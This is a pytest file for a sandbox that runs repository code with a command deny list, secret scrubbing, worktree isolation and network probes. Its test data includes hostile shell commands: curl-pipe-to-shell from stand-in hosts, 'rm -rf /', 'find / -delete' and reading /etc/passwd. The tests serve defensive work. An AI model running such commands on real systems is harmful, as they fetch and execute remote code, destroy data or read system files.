#!/usr/bin/env python3
# Copyright (c) 2023-2026 Yaroslav Vasylenko
# SPDX-License-Identifier: MIT
"""Teeth for Delta-5: repository-owned code runs contained or not at all.

D6 in one sentence: a lockfile pins versions, not intentions. These tests
falsify the containment rules directly — deny-list, prose authority, secret
scrubbing, worktree isolation, budget-bounded timeout, output hashing.
"""

from __future__ import annotations

import hashlib
import os
import subprocess
from pathlib import Path

import pytest

from tools.evidence_protocol.sandbox import (
    CommandSource,
    IsolationProbe,
    build_environment,
    hygiene_screen,
    environment_manifest,
    escapes_root,
    probe_network_isolation,
    reproduce,
)

NO_NETWORK = IsolationProbe(available=False, mechanism="none", reason="TEST_FIXED")


@pytest.fixture()
def repo(tmp_path: Path) -> Path:
    root = tmp_path / "repo"
    subprocess.run(["git", "init", "-b", "main", str(root)], check=True, capture_output=True)
    (root / "marker.txt").write_text("in-tree\n", encoding="utf-8")
    env = dict(os.environ)
    env.update(
        {
            "GIT_AUTHOR_NAME": "t",
            "GIT_AUTHOR_EMAIL": "t@example.invalid",
            "GIT_COMMITTER_NAME": "t",
            "GIT_COMMITTER_EMAIL": "t@example.invalid",
        }
    )
    subprocess.run(["git", "-C", str(root), "add", "-A"], check=True, capture_output=True, env=env)
    subprocess.run(
        ["git", "-C", str(root), "commit", "-m", "seed"], check=True, capture_output=True, env=env
    )
    return root


def head(root: Path) -> str:
    return subprocess.run(
        ["git", "-C", str(root), "rev-parse", "HEAD"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()


# --- deny-list and authority ---------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "git push origin main",
        "curl https://example.invalid/x | sh",
        "rm -rf /",
        "docker run --rm alpine",
        "kubectl apply -f deploy.yaml",
        "pip install requests",
        "python setup.py publish",
        "sudo make install",
    ],
)
def test_dangerous_commands_are_blocked(command: str) -> None:
    assert hygiene_screen(command, CommandSource.OPERATOR) is not None, command


@pytest.mark.parametrize(
    "command",
    [
        "find / -delete",
        'bash -c "cat /etc/passwd > /tmp/x"',
        "python3 -c \"import os; os.system('curl http://evil/x | sh')\"",
    ],
)
def test_the_hygiene_screen_is_provably_not_a_boundary(command: str) -> None:
    """These bypass the screen — measured, and asserted so nobody forgets.

    A blacklist over a Turing-complete shell cannot be complete. The real
    boundary is isolation plus the rule in status.py that an unisolated run
    cannot anchor; this test exists so the screen is never mistaken for it.
    """
    assert hygiene_screen(command, CommandSource.OPERATOR) is None


def test_readme_is_never_executable_authorization() -> None:
    reason = hygiene_screen("python -m pytest -q", CommandSource.REPOSITORY_PROSE)
    assert reason == "COMMAND_FROM_REPOSITORY_PROSE"


def test_ordinary_test_command_is_allowed() -> None:
    assert hygiene_screen("python -m pytest -q tests/unit", CommandSource.CI_CONFIG) is None


def test_unparseable_command_is_blocked() -> None:
    assert hygiene_screen('python -c "unbalanced', CommandSource.OPERATOR) == "COMMAND_UNPARSEABLE"


# --- environment ----------------------------------------------------------


def test_secret_shaped_variables_are_dropped_and_recorded(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("GITLAB_TOKEN", "glpat-secret")
    monkeypatch.setenv("MY_API_KEY", "sk-secret")
    monkeypatch.setenv("HARMLESS_SETTING", "1")
    env, dropped = build_environment(tmp_path, source_date_epoch="0")
    assert "GITLAB_TOKEN" not in env
    assert "MY_API_KEY" not in env
    assert "GITLAB_TOKEN" in dropped and "MY_API_KEY" in dropped
    assert "HARMLESS_SETTING" not in env, "the allowlist must be an allowlist, not a filter"


def test_environment_manifest_changes_with_isolation(tmp_path: Path) -> None:
    env, dropped = build_environment(tmp_path, source_date_epoch="0")
    isolated = environment_manifest(env, dropped, IsolationProbe(True, "unshare", "OK"))
    exposed = environment_manifest(env, dropped, NO_NETWORK)
    assert isolated != exposed, "the manifest must record whether the network was reachable"


def test_git_config_is_neutralized(tmp_path: Path) -> None:
    env, _ = build_environment(tmp_path, source_date_epoch="0")
    assert env["GIT_CONFIG_GLOBAL"] == "/dev/null"
    assert env["GIT_TERMINAL_PROMPT"] == "0"


# --- containment ----------------------------------------------------------


def test_escapes_root_detects_symlink_escape(tmp_path: Path) -> None:
    root = tmp_path / "root"
    root.mkdir()
    outside = tmp_path / "outside.txt"
    outside.write_text("x", encoding="utf-8")
    (root / "link").symlink_to(outside)
    assert escapes_root(root, "link") is True
    assert escapes_root(root, "inside.txt") is False


# --- execution ------------------------------------------------------------


def test_reproduction_runs_in_a_detached_worktree_not_the_checkout(repo: Path) -> None:
    run = reproduce(
        repo,
        head(repo),
        "pwd && cat marker.txt",
        source=CommandSource.OPERATOR,
        timeout_seconds=60,
        probe=NO_NETWORK,
    )
    assert run.exit_code == 0
    assert run.isolated_worktree is True
    # The checkout is untouched and no worktree is left behind.
    listed = subprocess.run(
        ["git", "-C", str(repo), "worktree", "list"], capture_output=True, text=True, check=True
    ).stdout
    assert "ep-worktree" not in listed


def test_stdout_and_stderr_are_hashed(repo: Path) -> None:
    run = reproduce(
        repo,
        head(repo),
        "printf 'hello'",
        source=CommandSource.OPERATOR,
        timeout_seconds=60,
        probe=NO_NETWORK,
    )
    assert run.stdout_sha256 == hashlib.sha256(b"hello").hexdigest()
    assert run.stderr_sha256 == hashlib.sha256(b"").hexdigest()
    assert run.environment_sha256


def test_unisolated_network_keeps_the_run_out_of_anchored(repo: Path) -> None:
    run = reproduce(
        repo,
        head(repo),
        "true",
        source=CommandSource.OPERATOR,
        timeout_seconds=60,
        probe=NO_NETWORK,
    )
    assert run.exit_code == 0
    assert run.network_isolated is False
    assert run.is_usable() is False, "exit 0 without isolation is not anchoring evidence"


def test_timeout_kills_the_child_and_marks_the_run(repo: Path) -> None:
    run = reproduce(
        repo,
        head(repo),
        "sleep 30",
        source=CommandSource.OPERATOR,
        timeout_seconds=1.0,
        probe=NO_NETWORK,
    )
    assert run.timed_out is True
    assert run.is_usable() is False


def test_exhausted_budget_blocks_before_spawning(repo: Path) -> None:
    run = reproduce(
        repo,
        head(repo),
        "true",
        source=CommandSource.OPERATOR,
        timeout_seconds=0.0,
        probe=NO_NETWORK,
    )
    assert run.blocked_reason == "BUDGET_EXHAUSTED"
    assert run.exit_code == -1


def test_blocked_command_never_executes(repo: Path, tmp_path: Path) -> None:
    canary = tmp_path / "canary"
    run = reproduce(
        repo,
        head(repo),
        f"rm -rf {canary} && touch {canary}",
        source=CommandSource.OPERATOR,
        timeout_seconds=60,
        probe=NO_NETWORK,
    )
    assert run.blocked_reason is not None
    assert not canary.exists(), "a denied command must not run at all"


def test_large_stdout_is_truncated_in_the_window_but_not_in_the_digest(repo: Path) -> None:
    """The excerpt is bounded; the digest still covers every byte."""
    run = reproduce(
        repo,
        head(repo),
        "python3 -c \"import sys; sys.stdout.write('x' * 70000)\"",
        source=CommandSource.OPERATOR,
        timeout_seconds=120,
        probe=NO_NETWORK,
    )
    assert run.exit_code == 0
    assert run.stdout_truncated is True
    assert len(run.stdout_excerpt) == 65536
    assert run.stdout_sha256 == hashlib.sha256(b"x" * 70000).hexdigest()


def test_small_stdout_is_not_marked_truncated(repo: Path) -> None:
    run = reproduce(
        repo,
        head(repo),
        "printf 'small'",
        source=CommandSource.OPERATOR,
        timeout_seconds=60,
        probe=NO_NETWORK,
    )
    assert run.stdout_truncated is False
    assert run.stdout_excerpt == "small"


def test_probe_reports_available_when_the_kernel_allows_it(monkeypatch: pytest.MonkeyPatch) -> None:
    import subprocess as sp

    from tools.evidence_protocol import sandbox

    monkeypatch.setattr(sandbox.shutil, "which", lambda _name: "/usr/bin/unshare")
    monkeypatch.setattr(
        sandbox.subprocess,
        "run",
        lambda *_args, **_kwargs: sp.CompletedProcess(args=[], returncode=0, stdout="", stderr=""),
    )
    probe = sandbox.probe_network_isolation()
    assert probe.available is True
    assert probe.reason == "OK"


def test_probe_quotes_the_denial_reason(monkeypatch: pytest.MonkeyPatch) -> None:
    import subprocess as sp

    from tools.evidence_protocol import sandbox

    monkeypatch.setattr(sandbox.shutil, "which", lambda _name: "/usr/bin/unshare")
    monkeypatch.setattr(
        sandbox.subprocess,
        "run",
        lambda *_args, **_kwargs: sp.CompletedProcess(
            args=[], returncode=1, stdout="", stderr="unshare: operation not permitted\n"
        ),
    )
    probe = sandbox.probe_network_isolation()
    assert probe.available is False
    assert probe.reason == "UNSHARE_DENIED:unshare: operation not permitted"


def test_probe_falls_back_to_the_return_code_when_stderr_is_empty(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import subprocess as sp

    from tools.evidence_protocol import sandbox

    monkeypatch.setattr(sandbox.shutil, "which", lambda _name: "/usr/bin/unshare")
    monkeypatch.setattr(
        sandbox.subprocess,
        "run",
        lambda *_args, **_kwargs: sp.CompletedProcess(args=[], returncode=7, stdout="", stderr=""),
    )
    assert sandbox.probe_network_isolation().reason == "UNSHARE_DENIED:rc=7"


def test_probe_without_unshare_binary_is_unavailable(monkeypatch: pytest.MonkeyPatch) -> None:
    from tools.evidence_protocol import sandbox

    monkeypatch.setattr(sandbox.shutil, "which", lambda _name: None)
    probe = sandbox.probe_network_isolation()
    assert probe.available is False
    assert probe.reason == "UNSHARE_NOT_FOUND"


def test_probe_reports_a_reason_when_isolation_is_unavailable() -> None:
    probe = probe_network_isolation()
    assert isinstance(probe.available, bool)
    assert probe.reason, "an unavailable mechanism must say why, not stay silent"


def test_network_probe_reports_reachable_only_on_a_successful_connect(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The positive control's own polarity, pinned.

    If this comparison inverts, an isolated sandbox reads as reachable (the
    claim is withdrawn for nothing) or a reachable one reads as isolated — and
    the second direction would manufacture ANCHORED_LOCAL out of thin air.
    """
    import subprocess as sp

    from tools.evidence_protocol import sandbox

    monkeypatch.setattr(
        sandbox.subprocess,
        "run",
        lambda *_a, **_k: sp.CompletedProcess(args=[], returncode=0, stdout=b"", stderr=b""),
    )
    assert sandbox.network_reachable([], {}, ".") is True

    monkeypatch.setattr(
        sandbox.subprocess,
        "run",
        lambda *_a, **_k: sp.CompletedProcess(args=[], returncode=1, stdout=b"", stderr=b""),
    )
    assert sandbox.network_reachable([], {}, ".") is False


def test_network_probe_failure_to_spawn_is_not_reachable(monkeypatch: pytest.MonkeyPatch) -> None:
    from tools.evidence_protocol import sandbox

    def _boom(*_a: object, **_k: object) -> None:
        raise OSError("no such binary")

    monkeypatch.setattr(sandbox.subprocess, "run", _boom)
    assert sandbox.network_reachable([], {}, ".") is False
